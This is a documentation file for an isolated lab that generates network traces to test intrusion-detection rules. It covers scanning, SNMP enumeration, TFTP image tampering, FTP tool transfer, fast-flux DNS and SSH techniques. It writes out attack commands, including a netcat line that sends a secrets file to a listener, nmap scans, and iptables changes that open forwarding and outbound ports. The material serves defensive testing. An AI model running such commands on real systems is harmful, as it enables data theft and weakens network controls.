# Group G4 labs: network discovery, transfer and SSH (issue #91 batch 3)

Real protocol traffic for 12 US26 G4 captures, built with cyberlab v1.8.0 on the DGX (Ubuntu 24.04 arm64, Docker 29.2.1).
These traces are for defensive detection-rule testing only. The accounts are throwaway lab values
(`labuser`/`labadmin:labpass`, `ftpuser:ftppass`) that exist only inside the lab containers.
Every executable is an inert MZ stub (`MZ`, zero padding, then the text `LAB-INERT-STUB`; it has no PE header and no code).
The "OS images" are inert text plus filler bytes. No traffic leaves the lab: each lab runs on an internal
`inhibit_ipv4` bridge on `198.51.100.128/27`, with server (victim) `198.51.100.130` and client/attacker (generator) `198.51.100.140`.

- **Where:** labs at `~/experiments/attack-us26-b3/labs/G4/attack-us26-b3-g4-<lab>/` and traces at
  `~/experiments/attack-us26-b3/traces/attack-us26-b3-g4-<lab>/<mode>.pcap`. Next to each trace:
  `<mode>.provenance.json` and `<mode>.md` (cyberlab's names), one `verify.json` per lab directory (the file
  `test_rule.sh` reads), and `profiles/{checksum-bad,pcapng}/`. Manifest: `~/experiments/attack-us26-b3/traces/G4-MANIFEST.tsv`.
  Copies here: `traces/<lab>/` (pcap, provenance and verify.json; no profiles) with `SHA256SUMS` and `G4-MANIFEST.tsv`.
- **Start-up frames:** every trace opens with the generator's own gratuitous/duplicate-address ARP (.140 asking for .140; frames 1-3 in nmap-sweep). It is not part of the technique.
- **Lab brief:** cyberlab's brief is `mission.md` (cyberlab has no mission.json). It sits next to `expect.json`, `mechanism.md` and `docker-compose.yml` in each lab dir.
- **Checks:** all 24 traces pass `cyberlab verify` and the `rule-test` profile set. One exception:
  `nmap-sweep` is ARP only, so `checksum-bad` has no TCP or UDP checksum to rewrite and FAILs by construction.
  Only its `pcapng` profile exists.
- **Images:** both images build from `ubuntu:24.04@sha256:168a88cc61bdd95c8f871e3903d4e0a525e340c2b28a70dadd6d1503ecc7c391`. The built images were removed after the run (`cyberlab down <lab> --images`).
  To rebuild one, run `cyberlab run <lab> <mode>`. Versions come from `dpkg-query` on the built images:

| Side | Packages (what Ubuntu 24.04 noble ships; some builds are older, e.g. nmap 2023-08 and tftp-hpa/steghide upstream releases) |
|---|---|
| server (`server-image/`) | openssh-server 1:9.6p1-3ubuntu13.20, dropbear-bin 2022.83-4, vsftpd 3.0.5-0ubuntu3.1, tftpd-hpa 5.2+20150808-1.4build1, snmpd 5.9.4+dfsg-1.1ubuntu3.3, bind9 1:9.18.39-0ubuntu0.24.04.9, netcat-openbsd 1.226-1ubuntu2, iptables 1.8.10-3ubuntu2, sudo 1.9.15p5, python3 3.12.3 |
| client (`client-image/`) | nmap 7.94+git20230807, snmp (net-snmp) 5.9.4, tftp-hpa 5.2, tnftp 20230507, openssh-client 9.6p1, sshpass 1.09, steghide 0.5.1-15, curl 8.5.0, dnsutils (dig) 9.18.39, python3-pil 10.2.0 |

Every lab directory holds the same `server-image/` and `client-image/`. There are three exceptions:
`tftp` adds a `chmod 0666` on the image file so tftpd-hpa accepts the overwrite, `snmp` drops a duplicate `udp:161` from snmpd's command line,
and `ssh` has a larger cover JPEG plus the one-line `ssh-iptables-2` command. In `server-image/entrypoint.sh`, `MODE` selects the
service that differs per technique. Frame numbers below come from tshark 4.2.5 in `cyberlab/tools:local`, run on the final traces.

## Reimplementations (Metasploit, tag 6.4.0 = commit b461f08ba3814614508938451552cffc33ac3c68)

| Lab file | Reproduces | Upstream file (sha256 at 6.4.0) |
|---|---|---|
| `client-image/snmp_enum_reimpl.py` | `auxiliary/scanner/snmp/snmp_enum`: SNMPv1, community `public`, TIMEOUT 1 s, RETRIES 1; one GetRequest per OID in module order, starting with sysName.0; a walk is one GetNext carrying every column, repeated until the index column leaves its subtree. Windows-only branches are skipped, as the module does against Linux. **Departure:** each walk is capped at 40 rows, and request ids are seeded. | [snmp_enum.rb](https://github.com/rapid7/metasploit-framework/blob/6.4.0/modules/auxiliary/scanner/snmp/snmp_enum.rb) f1fcbf27...; [snmp_client.rb](https://github.com/rapid7/metasploit-framework/blob/6.4.0/lib/msf/core/exploit/remote/snmp_client.rb) bbf20e81...; [lib/snmp/manager.rb](https://github.com/rapid7/metasploit-framework/blob/6.4.0/lib/snmp/manager.rb) 2d8e5020... (walk, RequestId) |
| `server-image/msf_ftp_server.py` | `auxiliary/server/ftp` plus the FtpServer mixin reply strings, copied verbatim (220/331/230/215/200/227/150/226/221/500 texts, LIST line format `Jan  1  2000`); STOR is refused with `500 Access denied`, as in the module | [ftp.rb](https://github.com/rapid7/metasploit-framework/blob/6.4.0/modules/auxiliary/server/ftp.rb) 22a4ba5f...; [ftp_server.rb](https://github.com/rapid7/metasploit-framework/blob/6.4.0/lib/msf/core/exploit/remote/ftp_server.rb) a35dc156... |

No Metasploit source is vendored. Everything else in this group is the **real** tool.

## Labs, modes and tshark-confirmed markers

### scan (T1018-Remote_System_Discovery-TCP; real nmap 7.94SVN)
| mode | A/B | markers (frame numbers) |
|---|---|---|
| nmap-sweep | attack | `nmap -n -sn 198.51.100.128/27`: ARP who-has from .140 to every address of the /27, from frame 4 on (.129 at frame 4, .130 at 5, .131 at 7...; at least 25 distinct targets), ARP reply from .130 (frames 6, 37, 59). No TCP. |
| nmap-scan | attack | 100 distinct SYN destination ports, 95 RST from the server. `-sS -sV --version-light --top-ports 100`: SYNs with **window 1024 and a single MSS 1460 option (`020405b4`)**, varying IP TTL (frames 8, 10, 13, 15...; at least 90 distinct ports); SYN/ACK from 53/80/22/21/8080 (frames 11, 16, 23, 26, 57); RST/ACK from closed ports; -sV probes `GET / HTTP/1.0\r\n\r\n` to 80 (frame 242) and 8080 (frame 244), DNS `version.bind` CHAOS TXT over TCP 53 (frame 240). |
| scan-benign | benign | curl 8.5.0 GET / (3x) on 80, dig www.corp.invalid, GET on 8080; at most 3 destination ports. |

### snmp (T1602.001-Data_from_Configuration_Repository-SNMP; net-snmp 5.9.4 agent)
| mode | A/B | kind | markers |
|---|---|---|---|
| snmp-enum | attack | reimplementation | v1 (`snmp.version == 0`), community `public`; GetRequest sysName.0 at frame 6, then sysDescr.0 (8), sysContact.0 (10)...; first walk at frame 36 is **one GetNext with all 9 ifTable columns** (1.3.6.1.2.1.2.2.1.{1,2,6,3,4,5,10,16,7}); hrSWInstalledName walk from frame 194; 291 frames, real GetResponses from the agent, no ICMP. |
| snmp-nms | benign | real | snmpget **v2c**, community `lab-nms-ro`, 5 polls of sysUpTime.0 + ifInOctets.1 + ifOutOctets.1 in one PDU (frames 6, 8, 10...). No GetNext. |
| snmp-nms-public | benign (hard negative) | real | snmpget **v1 public**, 5 polls of sysUpTime.0 + ifInOctets.1 (frames 6, 8, 10...). Same version and community as the attack, but no walk and no enumeration sequence. |

### ncexfil (T1011-Exfiltration_Over_Other_Network_Medium-TCP; real netcat-openbsd 1.226)
| mode | A/B | markers |
|---|---|---|
| nc-exfil | attack | `nc -N 198.51.100.130 8080 < secret.txt`: one 2221-byte raw segment to TCP 8080 (frame 9) starting `CONFIDENTIAL - lab-only fake data`, then fake CSV rows; no HTTP framing. The listener is `nc -l -p 8080`. |
| http-8080 | benign | curl GET `/`, `/index.html`, `/` to Python http.server on 8080 (frames 9, 22, 34; UA `curl/8.5.0`). |

### tftp (T1542.005-Pre-OS_Boot-TFTP; real tftp-hpa 5.2 client and server)
| mode | A/B | markers |
|---|---|---|
| tftp-os-image | attack | RRQ `c2960x-universalk9-mz.152-7.E6.bin` mode `octet` to UDP 69 (frame 6); DATA blocks 1..97 (tshark: last block 97) from an ephemeral port (frames 7, 9, 11...); payload begins `LAB-INERT-OS-IMAGE ... MODIFIED by rogue TFTP server`. |
| tftp-os-upload | attack | WRQ `c2960x-universalk9-mz.152-7.E6.bin` octet (frame 6); 33 DATA blocks (tshark: last block 33) written to the server. |
| tftp-config | benign | RRQ `startup-config.txt` mode `netascii` (frame 6), one DATA block. |

### ftp (T1105-Ingress_Tool_Transfer-FTP, T1570-Lateral_Tool_Transfer-FTP; tnftp 20230507 client)
| mode | A/B | kind | markers |
|---|---|---|---|
| ftp-c2-download | attack (T1105) | reimplementation (server) | `220 FTP Server Ready` (frame 9), `331 User name okay, need password...` (13), `230 Login OK` (15), `215 UNIX Type: L8` (17), `500 'FEAT ': command not understood.` (19), `500 'EPSV ': ...` (25), `227 Entering Passive Mode (198,51,100,130,117,68)` (27), `150 Opening ASCII mode data connection for /bin/ls` (32), `RETR tool.exe` (50), `150 Opening BINARY mode data connection for tool.exe` (51), MZ stub on the data connection (frame 52, `tcp.payload[0:2] == 4d:5a`). |
| ftp-lateral-upload | attack (T1570) | real vsftpd | `220 (vsFTPd 3.0.5)` (frame 9), `STOR lateral_tool.exe` (43), MZ stub to passive port 30004 (45), `226 Transfer complete.` (50). |
| ftp-lateral-download | attack (T1570) | real vsftpd | `RETR tool.exe` (frame 43), MZ stub from passive port 30001 (45). |
| ftp-benign | benign | real vsftpd | LIST (frame 41), `RETR report-2025-q1.txt` (frame 59), `STOR notes-upload.txt` (75); no .exe, no MZ. |

### dns (T1568.001-Dynamic_Resolution-DNS; real BIND 9.18.39 authoritative, dig client)
| mode | A/B | markers |
|---|---|---|
| dns-fastflux | attack | 15 answers for `www.flux.invalid` A, each with **5 A records at TTL 30** (frames 7, 9, 11...37). The set rotates every 2 s through local dynamic update (nsupdate -l, on loopback, not captured): 203.0.113.30-34 (frame 7), then .35-39 (9), .40-44 (13)... more than 15 distinct addresses. |
| dns-benign | benign | `www.corp.invalid` A TTL **3600** (frame 7), `corp.invalid` MX 3600 (9), `intranet.corp.invalid` A TTL **86400** (11), repeated 5x with stable answers. |

### ssh (T1021.004, T1001.002, T1200, T1599.001 SSH1/SSH2; real OpenSSH 9.6p1, Dropbear 2022.83, steghide 0.5.1)
In every mode the client banner `SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20` is at frame 9 and the server banner at frame 11. With an OpenSSH server, KEXINIT (msg 20) follows at frame 13 (client) and frame 15 (server). In `ssh-hw-addition` the Dropbear KEXINIT shares frame 11 with its banner, and the client KEXINIT is at frame 13.
After key exchange everything is encrypted.

| mode | A/B | capture | server banner | TCP bytes (both directions) |
|---|---|---|---|---|
| ssh-session | attack | T1021.004 | OpenSSH_9.6p1 | 14 kB, interactive PTY (id, hostname, uname, ls) |
| scp-stego-jpg | attack | T1001.002 | OpenSSH_9.6p1 | 164 kB, scp of `IMG_2041.jpg` carrying a steghide-embedded fake secret |
| ssh-iptables-1 | attack | T1599.001-SSH1 | OpenSSH_9.6p1 | 11 kB, exec channel: sudo iptables -P FORWARD/OUTPUT ACCEPT, OUTPUT accept, nat MASQUERADE, iptables-save (all applied in the victim's own netns) |
| ssh-iptables-2 | attack | T1599.001-SSH2 | OpenSSH_9.6p1 | 12 kB, PTY (-tt): iptables -L, FORWARD accept for the /27, OUTPUT accept 443/4444, iptables-save |
| ssh-hw-addition | attack | T1200 | **SSH-2.0-dropbear_2022.83** (frame 11) | 6 kB, exec on the added device |
| ssh-benign | benign | all SSH | OpenSSH_9.6p1 | 12 kB, admin PTY (uptime, df, ls, cat) |
| scp-benign | benign | T1001.002 | OpenSSH_9.6p1 | 164 kB, scp of the same cover JPEG (`IMG_2040.jpg`) without hidden data |

**These SSH traces carry no content signal.** Every technique is a normal SSH-2 session whose commands and
file contents are encrypted, so the wire looks the same as benign SSH: the same banners and KEXINIT, and similar sizes and timing.
`scp-stego-jpg` and `scp-benign` differ by under 0.2 kB. Two observable signals exist. One is the server banner when the added
hardware runs an embedded SSH server (Dropbear in `ssh-hw-addition`); that is a modelling choice, since a Raspberry-Pi-style
implant could just as well run OpenSSH. The other is a new SSH server or peer (host or flow novelty, outside a single-trace rule).
Rule writers decide whether a rule is meaningful here.

## Notes for rule writers
- **Profiles with test_rule.sh:** `--profiles rule-test` requires the traces to be passed from the lab's `out/` dir:
  `~/experiments/attack-us26-b3/labs/G4/attack-us26-b3-g4-<lab>/out/<mode>.pcap` (world-readable; profiled copies in `out/profiles/`).
  `nmap-sweep` has no `checksum-bad` record (ARP only), so test_rule.sh will report FAIL profile for it. That is expected, not a rule defect.
- **Oversized frames (GRO on the capture veth):** nc-exfil (one 2287-byte frame), ftp-benign (1546), every ssh trace (1602), and
  scp-stego-jpg/scp-benign (up to 43506) contain frames over 1514 bytes. Engines handle them, but check your snaplen and any reassembly settings.
- **snmpd in the other labs:** only the snmp lab's victim runs snmpd. In the other six labs the duplicate `udp:161` makes snmpd exit at start (UDP 161 is closed there; nmap-scan therefore shows no SNMP).

## Readings and departures (stated, not settled)
- **T1599.001 SSH1/SSH2**: read as two capture indices of the same technique, not SSH protocol 1, so there are two iptables variants (exec vs PTY).
  The dataset's iptables changes are on a boundary device; here they apply to the victim container's own netns (`cap_add: NET_ADMIN`).
- **T1200**: modelled as the attacker logging into an added device that runs its own SSH server (Dropbear). The opposite reading
  (the implant calls out) was not produced.
- **T1542.005**: the TFTP leg only. The SSH step that points the device at the rogue server is not part of a TFTP capture. "Spoofing" is
  modelled as the server being attacker-controlled; there is no IP takeover of a legitimate server.
- **T1105** (tool "Metasploit, FTP"): the C2 server is the Metasploit FTP server module (reimplemented) and the client is tnftp.
  **T1570** (tool "Metasploit"): the Metasploit FTP server refuses STOR, so lateral transfer uses a real vsftpd host (STOR and RETR modes).
- **T1602.001**: `snmp_enum` is the Metasploit module chosen. Other modules (`snmp_login`, Cisco config TFTP copy via SNMP set) were not traced.
- **T1568.001**: the Metasploit C2 session to the fluxing addresses is not produced. The answers are TEST-NET-3 addresses that no lab host
  holds. TTL 30 is a chosen "low TTL", not a value from the dataset.
- **T1001.002**: only the SSH/scp leg is produced. Covenant and PowerShell are not reproduced; the capture protocol is SSH, and the embedded data is encrypted on the wire anyway.
- **T1018**: two modes are given (ARP sweep, SYN+version scan). The dataset row says "Service and port discovery", so `nmap-scan` is the closest match.
- **Not produced:** nothing gating. The benign-noise set was not rerun; use `~/experiments/attack-us26-b2/refresh/traces/benign-noise/`.
- **Rule hints:** `HOME_NET` = `198.51.100.128/27`. With both ends inside it, rules that need an EXTERNAL_NET peer (e.g. nc-exfil "to outside")
  need HOME_NET narrowed to `198.51.100.140/32`, or the reverse, at replay time.
